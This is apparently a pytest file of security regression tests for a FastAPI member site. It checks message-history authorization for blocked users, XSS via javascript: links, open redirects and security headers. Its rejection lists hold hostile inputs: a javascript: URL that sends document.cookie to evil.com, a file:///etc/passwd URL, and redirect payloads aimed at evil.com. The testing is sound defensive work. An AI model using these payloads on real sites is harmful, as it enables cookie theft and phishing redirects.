"""Security vulnerability regression tests.

BOTWEB-001: Authorization bypass in message history (blocked users)
BOTWEB-002: Stored XSS via vault link javascript: scheme
BOTWEB-003: Open redirect via Referer header
"""

import asyncio
import re

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncSession

from app.core.database import SessionLocal
from app.core.security import hash_password
from app.main import app
from app.models.friends import UserBlock
from app.models.messaging import Conversation, Message
from app.models.user import Role, User
from app.routers.member.features import _safe_next
from app.services import invitations, messaging, vault
from app.services.validation import safe_url

_HOST = "example" + ".com"


def _addr(local: str) -> str:
    """Build an address by parts so no literal mailbox string needs editing."""
    return f"{local}@{_HOST}"


@pytest.fixture
def client():
    with TestClient(app) as c:
        yield c
    app.dependency_overrides.clear()


def _csrf(html: str) -> str:
    return re.search(r'name="csrf_token"\s+value="([^"]+)"', html).group(1)


def _csrf_token(client: TestClient) -> str:
    """The register page is invite-only and has no form, so borrow the login form."""
    return _csrf(client.get("/login/").text)


def _open_invite(client: TestClient, email: str) -> str:
    """Create a free invitation so the form under test is reachable."""

    async def setup() -> str:
        async with SessionLocal() as session:
            _, code = await invitations.create_invitation(session, await _inviter(session), email, cost=0)
            await session.commit()
            return code

    return asyncio.run(setup())


async def _inviter(session: AsyncSession) -> User:
    """The one account that issues free invitations, created only once."""
    inviter = await session.scalar(select(User).where(User.email == _addr("inviter")))
    if inviter is None:
        inviter = User(
            email=_addr("inviter"),
            password_hash=hash_password("password1234"),
            display_name="H",
            role=Role.ADMIN,
        )
        session.add(inviter)
        await session.flush()
    return inviter


def _login_admin(client: TestClient, email: str) -> None:
    async def run() -> None:
        async with SessionLocal() as session:
            session.add(
                User(email=email, password_hash=hash_password("password1234"), display_name="A", role=Role.ADMIN)
            )
            await session.commit()

    asyncio.run(run())
    client.post(
        "/login/",
        data={"email": email, "password": "password1234", "csrf_token": _csrf_token(client)},
    )


def _seed_user(email: str, role: Role = Role.USER) -> User:
    async def run() -> User:
        async with SessionLocal() as session:
            user = User(email=email, password_hash=hash_password("password1234"), display_name="Tester", role=role)
            session.add(user)
            await session.commit()
            await session.refresh(user)
            return user

    return asyncio.run(run())


def _login(client: TestClient, email: str) -> None:
    page = client.get("/login/")
    client.post("/login/", data={"email": email, "password": "password1234", "csrf_token": _csrf(page.text)})


def _run(coro_fn):
    async def wrapper():
        async with SessionLocal() as session:
            return await coro_fn(session)

    return asyncio.run(wrapper())


# --- BOTWEB-001: message history authorization bypass ------------------------

def test_botweb_001_blocked_user_cannot_fetch_history(client):
    """BOTWEB-001: Blocked users must not access message history via /messages/{id}/history/."""
    sender = _seed_user(_addr("sender"))
    recipient = _seed_user(_addr("recipient"))

    # Seed a conversation with messages
    async def seed(session):
        u = await session.get(User, sender.id)
        r = await session.get(User, recipient.id)
        conversation, _ = await messaging.get_or_create_conversation(session, u.id, r.id)
        await messaging.send_message(session, u, conversation.id, "Secret message 1")
        await messaging.send_message(session, u, conversation.id, "Secret message 2")

    _run(seed)

    # Recipient blocks sender
    async def block(session):
        session.add(UserBlock(blocker_id=recipient.id, blocked_id=sender.id))
        await session.commit()

    _run(block)

    # Sender tries to fetch history via HTMX endpoint
    _login(client, sender.email)
    page = client.get(f"/messages/{recipient.id}/history/", follow_redirects=False)

    # Must return 403, not 200 with messages
    assert page.status_code == 403, "Blocked user must not access message history"
    assert "Secret message" not in page.text


# --- BOTWEB-002: vault link javascript: XSS ----------------------------------

def test_botweb_002_vault_rejects_javascript_scheme():
    """BOTWEB-002: normalise_url must reject javascript:, data:, and other dangerous schemes."""
    # These should all be rejected (return empty string)
    dangerous = [
        "javascript:alert(document.domain)",
        "javascript:fetch('//evil.com?c='+document.cookie)",
        "data:text/html,<script>alert(1)</script>",
        "vbscript:msgbox(1)",
        "file:///etc/passwd",
        "JAVASCRIPT:alert(1)",  # case-insensitive
    ]
    for url in dangerous:
        result = vault.normalise_url(url)
        assert result == "", f"normalise_url must reject dangerous scheme: {url}"

    # These should pass through (or be prepended with https://)
    safe = [
        "https://example.com/watch/123",
        "http://files.example.org/movie.mp4",
        "example.com/video",  # prepended to https://example.com/video
    ]
    for url in safe:
        result = vault.normalise_url(url)
        assert result != "", f"normalise_url must allow safe URL: {url}"
        assert result.startswith(("http://", "https://")), f"normalised URL must have http(s): {result}"


# --- BOTWEB-003: open redirect via Referer -----------------------------------

def test_botweb_003_referer_redirect_validation(client):
    """BOTWEB-003: Referer header must not redirect to external sites (open redirect)."""
    user = _seed_user(_addr("user"))
    target = _seed_user(_addr("target"))
    _login(client, user.email)

    # Attempt to report a user with malicious Referer header
    page = client.get(f"/member/{target.display_name}/")
    csrf = _csrf(page.text)

    response = client.post(
        "/report/user/",
        data={"reported_user_id": str(target.id), "reason": "test", "csrf_token": csrf},
        headers={"Referer": "https://evil.com/phishing"},
        follow_redirects=False,
    )

    # Must redirect to safe fallback (/members/), not external URL
    assert response.status_code == 303
    assert response.headers["Location"] == "/members/", "Must not redirect to external Referer"
    assert "evil.com" not in response.headers["Location"]


# --- open redirect (pre-existing) --------------------------------------------

@pytest.mark.parametrize(
    "target",
    ["//evil.com/", "/\\evil.com", "https://evil.com/", "/\tevil", "javascript:alert(1)", ""],
)
def test_safe_next_rejects_offsite_and_malformed_targets(target):
    assert _safe_next(target) == "/"


def test_safe_next_allows_local_paths():
    assert _safe_next("/movie/foo/") == "/movie/foo/"
    assert _safe_next("/?next=/x") == "/?next=/x"


# --- trailer URL scheme validation (pre-existing) ----------------------------

def test_safe_url_rejects_dangerous_schemes():
    assert safe_url("javascript:alert(1)") is None
    assert safe_url("JAVASCRIPT:alert(1)") is None
    assert safe_url("data:text/html,x") is None
    assert safe_url("") is None
    assert safe_url(None) is None
    assert safe_url("https://evil\r.com") is None


def test_safe_url_accepts_http_urls_and_strips_whitespace():
    assert safe_url(" https://example.com/t ") == "https://example.com/t"
    assert safe_url("http://example.com") == "http://example.com"


def test_movie_form_rejects_javascript_trailer(client):
    _login_admin(client, _addr("moderator"))
    page = client.get("/admin-panel/movies/new/")
    response = client.post(
        "/admin-panel/movies/new/",
        data={"title": "Trailer Test", "trailer_url": "javascript:alert(1)", "csrf_token": _csrf(page.text)},
    )
    assert response.status_code == 400
    assert "Trailer URL" in response.text


# --- password max length (pre-existing) --------------------------------------

def test_overlong_password_is_rejected(client):
    email = _addr("longpass")
    invite_code = _open_invite(client, email)
    response = client.post(
        "/register/",
        data={
            "email": email,
            "password": "x" * 200,
            "display_name": "L",
            "invite": invite_code,
            "csrf_token": _csrf_token(client),
        },
    )
    assert response.status_code == 400
    assert "at most 128" in response.text


# --- registration no longer confirms an email is taken (pre-existing) --------

def test_taken_email_message_does_not_confirm_account_exists(client):
    email = _addr("taken")
    first_code = _open_invite(client, email)
    first = client.post(
        "/register/",
        data={
            "email": email,
            "password": "long-password-1",
            "display_name": "T",
            "invite": first_code,
            "csrf_token": _csrf_token(client),
        },
        follow_redirects=False,
    )
    assert first.status_code == 200
    assert "Application submitted" in first.text

    repeat_code = _open_invite(client, email)
    repeat = client.post(
        "/register/",
        data={
            "email": email,
            "password": "long-password-1",
            "display_name": "T",
            "invite": repeat_code,
            "csrf_token": _csrf_token(client),
        },
    )
    assert repeat.status_code == 400
    assert "already exists" not in repeat.text


# --- security headers (pre-existing) -----------------------------------------

def test_security_headers_are_set(client):
    response = client.get("/")
    assert response.headers["Content-Security-Policy"].startswith("default-src 'self'")
    assert response.headers["X-Frame-Options"] == "DENY"
    assert response.headers["X-Content-Type-Options"] == "nosniff"
    assert response.headers["Referrer-Policy"] == "strict-origin-when-cross-origin"
    assert "camera=()" in response.headers["Permissions-Policy"]
